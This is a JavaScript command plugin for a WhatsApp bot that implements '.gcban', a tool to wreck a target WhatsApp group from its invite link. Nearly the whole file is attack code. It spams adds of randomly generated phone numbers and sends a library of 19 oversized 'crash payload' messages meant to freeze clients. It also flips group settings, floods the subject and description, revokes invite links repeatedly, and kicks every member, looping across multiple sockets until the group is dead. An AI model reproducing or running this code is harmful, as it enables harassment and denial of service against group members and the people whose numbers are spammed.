const { cmd } = require("../command");

// ᴅʀᴀxᴇɴ-ᴍɪɴɪ ULTRA GC BAN v2 — HARDCORE
// Multi-vector: add-spam + crash payloads + kick-all + settings + subject + invite + multi-socket

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

let activeSockets = null;
try { activeSockets = require("../lib/sockets").activeSockets; } catch (_) {}

// ─── Owner check — bot deployer / fromMe / config owner ───────────────────
function checkOwner(conn, m) {
    if (m?.key?.fromMe) return true;

    const botNumber = String(conn?.user?.id || "").split(":")[0].replace(/\D/g, "");
    const senderNumber = String(m?.sender || m?.key?.participant || "").split(":")[0].replace(/\D/g, "");

    if (botNumber && senderNumber && botNumber === senderNumber) return true;

    try {
        const config = require("../config");
        const owners = [].concat(
            config?.owner || [],
            config?.owners || [],
            global?.owner || [],
            global?.owners || []
        ).map((n) => String(n).replace(/\D/g, ""));
        if (owners.includes(senderNumber)) return true;
    } catch {}

    return false;
}

// ─── Country pools ────────────────────────────────────────────────────────
const POOLS = [
    { p: "62",  min: 800000000,  max: 899999999  },
    { p: "1",   min: 2000000000, max: 9999999999 },
    { p: "91",  min: 7000000000, max: 9999999999 },
    { p: "55",  min: 1100000000, max: 9999999999 },
    { p: "234", min: 7000000000, max: 9999999999 },
    { p: "92",  min: 3000000000, max: 3999999999 },
    { p: "44",  min: 7000000000, max: 7999999999 },
    { p: "20",  min: 1000000000, max: 1299999999 },
    { p: "49",  min: 1500000000, max: 1799999999 },
    { p: "33",  min: 600000000,  max: 799999999  },
    { p: "7",   min: 9000000000, max: 9999999999 },
    { p: "86",  min: 1300000000, max: 1999999999 },
    { p: "81",  min: 7000000000, max: 9999999999 },
    { p: "82",  min: 1000000000, max: 1099999999 },
    { p: "966", min: 500000000,  max: 599999999  }
];

function fakeJid() {
    const c = POOLS[Math.floor(Math.random() * POOLS.length)];
    const n = Math.floor(c.min + Math.random() * (c.max - c.min + 1));
    return `${c.p}${n}@s.whatsapp.net`;
}

// ─── Resolve invite link → JID ────────────────────────────────────────────
async function resolveJid(conn, raw) {
    raw = String(raw || "").trim();
    if (raw.endsWith("@g.us")) return raw;
    let code = "";
    if (raw.includes("chat.whatsapp.com/")) {
        code = raw.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
    } else {
        code = raw.replace(/^https?:\/\//i, "").split("?")[0].trim();
    }
    if (!code) return null;
    try {
        const r = await conn.groupAcceptInvite(code);
        const jid = String(r ?? "").trim();
        return jid.endsWith("@g.us") ? jid : null;
    } catch { return null; }
}

// ─── Check if group is dead ───────────────────────────────────────────────
async function isDead(conn, jid) {
    try {
        const meta = await conn.groupMetadata(jid);
        return !meta?.participants?.length;
    } catch (e) {
        const m = String(e?.message || "").toLowerCase();
        const c = e?.output?.statusCode ?? e?.data?.output?.statusCode;
        return (
            c === 401 || c === 403 || c === 404 ||
            m.includes("forbidden") || m.includes("not-authorized") ||
            m.includes("item-not-found") || m.includes("gone") ||
            m.includes("not found") || m.includes("not a participant")
        );
    }
}

// ─── Collect all sockets ──────────────────────────────────────────────────
function allSockets(conn) {
    const out = [], seen = new Set();
    const add = (s) => { if (s && !seen.has(s)) { seen.add(s); out.push(s); } };
    add(conn);
    if (activeSockets?.size) {
        for (const [, s] of activeSockets) add(s);
    }
    return out;
}

// ─── Attack 1: Bulk fake-number add spam ──────────────────────────────────
async function attackAdd(conn, jid, count) {
    const batch = [];
    for (let i = 0; i < count; i++) {
        batch.push(
            conn.groupParticipantsUpdate(jid, [fakeJid()], "add").catch(() => {})
        );
    }
    await Promise.allSettled(batch);
}

// ─── Attack 2: Full crash payload library ─────────────────────────────────
function buildCrashPayloads() {
    return [
        // 1. Interactive overflow
        {
            interactiveMessage: {
                body: { text: "💀".repeat(40000) },
                nativeFlowMessage: {
                    buttons: Array.from({ length: 200 }, () => ({
                        name: "quick_reply",
                        buttonParamsJson: JSON.stringify({
                            display_text: "💀".repeat(2000),
                            id: "x".repeat(5000)
                        })
                    }))
                },
                contextInfo: { quotedMessage: { stickerPackMessage: {} } }
            }
        },

        // 2. Extended text flood
        {
            extendedTextMessage: {
                text: "💀".repeat(60000),
                contextInfo: {
                    quotedMessage: {
                        extendedTextMessage: { text: "💀".repeat(10000) }
                    }
                }
            }
        },

        // 3. Group status overflow
        {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: { text: "💀".repeat(3000) },
                        nativeFlowMessage: {
                            buttons: Array.from({ length: 200 }, () => ({
                                name: "quick_reply",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "💀".repeat(2000),
                                    id: "x".repeat(5000)
                                })
                            }))
                        },
                        contextInfo: { quotedMessage: { stickerPackMessage: {} } }
                    }
                }
            }
        },

        // 4. XGC group invite overflow
        {
            groupInviteMessage: {
                groupName: "ཹ".repeat(65000).repeat(2),
                groupJid: "561611-1627579259@g.us",
                inviteCode: "h+64P9RhJDzgXSPf",
                inviteExpiration: 32503680000,
                caption: "",
                thumbnail: null,
                contextInfo: {}
            }
        },

        // 5. Sticker pack overflow
        {
            stickerPackMessage: {
                name: "💀".repeat(10000),
                publisher: "💀".repeat(10000),
                packId: "x".repeat(10000),
                packDescription: "💀".repeat(10000),
                stickers: Array.from({ length: 300 }, () => ({
                    fileName: "💀".repeat(5000),
                    emojis: ["💀"],
                    isAnimated: false,
                    isLottie: false
                }))
            }
        },

        // 6. Poll overflow
        {
            pollCreationMessage: {
                name: "💀".repeat(50000),
                options: Array.from({ length: 200 }, (_, i) => ({
                    optionName: "💀".repeat(2000) + i
                })),
                selectableOptionsCount: 1
            }
        },

        // 7. Buttons overflow
        {
            buttonsMessage: {
                contentText: "💀".repeat(30000),
                footerText: "💀".repeat(10000),
                headerText: "💀".repeat(10000),
                buttons: Array.from({ length: 500 }, () => ({
                    buttonId: "x".repeat(3000),
                    buttonText: { displayText: "💀".repeat(2000) },
                    type: 1
                })),
                headerType: 1
            }
        },

        // 8. Mention spam
        {
            extendedTextMessage: {
                text: "💀".repeat(10000),
                contextInfo: {
                    mentionedJid: Array.from({ length: 5000 }, (_, i) =>
                        `${10000000000 + i}@s.whatsapp.net`
                    ),
                    body: "💀".repeat(10000)
                }
            }
        },

        // 9. Contact vcard overflow
        {
            contactMessage: {
                displayName: "💀".repeat(5000),
                vcard: Array.from({ length: 500 }, (_, i) =>
                    `BEGIN:VCARD\nVERSION:3.0\nFN:💀${i}\nTEL:+${1000000000 + i}\nEND:VCARD\n`
                ).join("")
            }
        },

        // 10. Location invalid + huge thumbnail
        {
            locationMessage: {
                degreesLatitude: 999999,
                degreesLongitude: 999999,
                name: "💀".repeat(30000),
                address: "💀".repeat(30000),
                url: "💀".repeat(10000),
                jpegThumbnail: Buffer.alloc(50000).toString("base64")
            }
        },

        // 11. View once abuse
        {
            viewOnceMessageV2: {
                message: { extendedTextMessage: { text: "💀".repeat(60000) } }
            }
        },

        // 12. Protocol message abuse
        {
            protocolMessage: {
                type: 0,
                key: {
                    remoteJid: "x@s.whatsapp.net",
                    fromMe: false,
                    id: "x".repeat(5000),
                    participant: "x@s.whatsapp.net"
                },
                ephemeralExpiration: 999999,
                ephemeralSettingTimestamp: 999999999,
                editedMessage: { extendedTextMessage: { text: "💀".repeat(30000) } }
            }
        },

        // 13. Edited message abuse
        {
            editedMessage: {
                message: { extendedTextMessage: { text: "💀".repeat(50000) } },
                contextInfo: {
                    quotedMessage: {
                        extendedTextMessage: { text: "💀".repeat(10000) }
                    }
                }
            }
        },

        // 14. Reaction flood
        {
            reactionMessage: {
                text: "💀".repeat(10000),
                key: {
                    remoteJid: "x@s.whatsapp.net",
                    fromMe: false,
                    id: "x".repeat(5000)
                },
                senderTimestampMs: 1
            }
        },

        // 15. Template overflow
        {
            templateMessage: {
                hydratedTemplate: {
                    hydratedContentText: "💀".repeat(30000),
                    hydratedFooterText: "💀".repeat(10000),
                    hydratedButtons: Array.from({ length: 100 }, (_, i) => ({
                        index: i,
                        quickReplyButton: {
                            displayText: "💀".repeat(2000),
                            id: "x".repeat(3000)
                        }
                    }))
                }
            }
        },

        // 16. Ephemeral abuse
        {
            ephemeralMessage: {
                message: { extendedTextMessage: { text: "💀".repeat(60000) } }
            }
        },

        // 17. Corrupt image media
        {
            imageMessage: {
                url: "https://example.com/x",
                mimetype: "image/jpeg",
                caption: "💀".repeat(30000),
                fileSha256: Buffer.alloc(32).toString("base64"),
                fileLength: 999999999999,
                height: 999999,
                width: 999999,
                mediaKey: Buffer.alloc(32).toString("base64"),
                fileEncSha256: Buffer.alloc(32).toString("base64"),
                directPath: "x".repeat(5000),
                mediaKeyTimestamp: 999999999,
                jpegThumbnail: Buffer.alloc(100000).toString("base64")
            }
        },

        // 18. Context info blowup
        {
            extendedTextMessage: {
                text: "💀".repeat(30000),
                contextInfo: {
                    participant: "x".repeat(5000),
                    remoteJid: "x".repeat(5000),
                    quotedMessage: { conversation: "💀".repeat(20000) },
                    mentionedJid: Array.from({ length: 1000 }, () =>
                        "x".repeat(2000) + "@s.whatsapp.net"
                    )
                }
            }
        },

        // 19. Quoted recursion
        (() => {
            let inner = { extendedTextMessage: { text: "💀".repeat(5000) } };
            for (let i = 0; i < 20; i++) {
                inner = {
                    extendedTextMessage: {
                        text: "💀".repeat(5000),
                        contextInfo: { quotedMessage: inner }
                    }
                };
            }
            return inner;
        })()
    ];
}

// ─── Fire all crash payloads — concurrent ─────────────────────────────────
async function attackFreeze(conn, jid) {
    const payloads = buildCrashPayloads();
    const tasks = payloads.map((p) => conn.relayMessage(jid, p, {}).catch(() => {}));
    await Promise.allSettled(tasks);
    await sleep(40);
}

// ─── Attack 3: Settings + subject + description spam ──────────────────────
async function attackSettings(conn, jid) {
    const toggles = [
        () => conn.groupSettingUpdate(jid, "announcement").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "not_announcement").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "locked").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "unlocked").catch(() => {})
    ];
    for (const t of toggles) {
        await t();
        await sleep(40);
    }

    // Subject / description spam (if API available)
    try {
        if (typeof conn.groupUpdateSubject === "function") {
            await conn.groupUpdateSubject(jid, "💀".repeat(50000)).catch(() => {});
            await sleep(30);
            await conn.groupUpdateSubject(jid, "x".repeat(50000)).catch(() => {});
        }
    } catch {}
    try {
        if (typeof conn.groupUpdateDescription === "function") {
            await conn.groupUpdateDescription(jid, "💀".repeat(50000)).catch(() => {});
        }
    } catch {}
}

// ─── Attack 4: Invite link revoke spam ────────────────────────────────────
async function attackInvite(conn, jid) {
    for (let i = 0; i < 15; i++) {
        await conn.groupRevokeInvite(jid).catch(() => {});
        await sleep(40);
    }
}

// ─── Attack 5: Kick / remove all participants if bot is admin ─────────────
async function attackKickAll(conn, jid) {
    try {
        const meta = await conn.groupMetadata(jid);
        const participants = meta?.participants || [];
        if (!participants.length) return;

        const botId = String(conn?.user?.id || "").split(":")[0].replace(/\D/g, "");
        const targets = participants
            .map((p) => p.id)
            .filter((id) => {
                const num = String(id).split(":")[0].replace(/\D/g, "");
                return num !== botId;
            });

        // remove in chunks of 5
        for (let i = 0; i < targets.length; i += 5) {
            const chunk = targets.slice(i, i + 5);
            await conn.groupParticipantsUpdate(jid, chunk, "remove").catch(() => {});
            await sleep(40);
        }
    } catch {}
}

// ─── Progress bar ─────────────────────────────────────────────────────────
function bar(done, total) {
    const pct = Math.round((done / total) * 100);
    const f = Math.round(pct / 10);
    return `${pct}% ${"█".repeat(f)}${"░".repeat(10 - f)}`;
}

// ─── Cards ────────────────────────────────────────────────────────────────
function statusCard(target, round, max, totalAdds, dead, sockets) {
    return [
        `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮`,
        ``,
        `💀 *ULTRA GC BAN v2*`,
        ``,
        `🎯 *Target:* ${target}`,
        `🔄 *Round:* ${round}/${max}`,
        `🔥 *Adds Fired:* ${totalAdds}`,
        `⚡ *Crash Payloads:* ${round * 19 * sockets}`,
        `⚙️ *Settings Toggles:* ${Math.floor(round / 3) * 4}`,
        `🔗 *Invite Revokes:* ${Math.floor(round / 5) * 15}`,
        `🥾 *Kick Cycles:* ${Math.floor(round / 4)}`,
        `📡 *Sockets:* ${sockets}`,
        `📊 *Progress:* ${bar(round, max)}`,
        `📌 *Status:* ${dead ? "✅ Group Dead" : "⏳ Running..."}`,
        ``,
        `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`
    ].join("\n");
}

function resultCard(target, round, totalAdds, dead, sockets) {
    return [
        `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮`,
        ``,
        dead ? `✅ *GROUP BANNED*` : `⚠️ *MAX ROUNDS REACHED*`,
        ``,
        `🎯 *Target:* ${target}`,
        `🔄 *Rounds:* ${round}`,
        `🔥 *Total Fake Adds:* ${totalAdds}`,
        `❄️ *Crash Payloads:* ${round * 19 * sockets}`,
        `⚙️ *Settings Attacks:* ${Math.floor(round / 3) * 4}`,
        `🔗 *Invite Revokes:* ${Math.floor(round / 5) * 15}`,
        `🥾 *Kick Cycles:* ${Math.floor(round / 4)}`,
        `📡 *Sockets Used:* ${sockets}`,
        ``,
        `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`
    ].join("\n");
}

// ══════════════════════════════════════════════════════════════════════════
// COMMAND — .gcban
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gcban",
    alias: ["gban", "groupban", "ban", "nukegc"],
    use: ".gcban <group_link or JID>",
    desc: "ULTRA GC BAN v2 — 19 crash vectors + add-spam + kick-all + multi-socket.",
    category: "owner",
    react: "💀",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("💀 Group link ya JID do!\nExample: .gcban https://chat.whatsapp.com/XXXXX");

        const targetJid = await resolveJid(conn, q);
        if (!targetJid) return reply("❌ Invalid group link ya JID.");

        const MAX_ROUNDS = 80;
        const ADDS_PER_ROUND = 150;
        const ROUND_DELAY = 100;

        let round = 0;
        let totalAdds = 0;
        let dead = false;

        const sockets = allSockets(conn);

        const initMsg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n` +
                  `💀 *ULTRA GC BAN v2 INITIATED*\n\n` +
                  `🎯 Target: ${targetJid}\n` +
                  `📡 Sockets: ${sockets.length}\n` +
                  `⚡ Vectors: 19 crash + add + kick-all + settings + subject + invite\n` +
                  `🔄 Max Rounds: ${MAX_ROUNDS}\n\n` +
                  `⏳ Starting...`
        }, { quoted: mek });

        while (!dead && round < MAX_ROUNDS) {
            round++;

            for (const sock of sockets) {
                // 1. Add spam
                await attackAdd(sock, targetJid, ADDS_PER_ROUND);
                totalAdds += ADDS_PER_ROUND;

                // 2. Crash payloads (19 vectors concurrent)
                await attackFreeze(sock, targetJid);

                // 3. Kick-all every 4 rounds
                if (round % 4 === 0) await attackKickAll(sock, targetJid);
            }

            // Settings / subject / description every 3 rounds (main socket only)
            if (round % 3 === 0) await attackSettings(conn, targetJid);

            // Invite revoke every 5 rounds
            if (round % 5 === 0) await attackInvite(conn, targetJid);

            // Dead check
            dead = await isDead(conn, targetJid);

            // Progress edit
            if (initMsg?.key && round % 2 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard(targetJid, round, MAX_ROUNDS, totalAdds, dead, sockets.length),
                    edit: initMsg.key
                }).catch(() => {});
            }

            if (!dead) await sleep(ROUND_DELAY);
        }

        const finalText = resultCard(targetJid, round, totalAdds, dead, sockets.length);
        if (initMsg?.key) {
            await conn.sendMessage(from, { text: finalText, edit: initMsg.key }).catch(() => {});
        } else {
            reply(finalText);
        }

        await conn.sendMessage(from, {
            react: { text: dead ? '✅' : '💀', key: mek.key }
        }).catch(() => {});
    } catch (e) {
        console.error("DRAXEN GCBAN ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});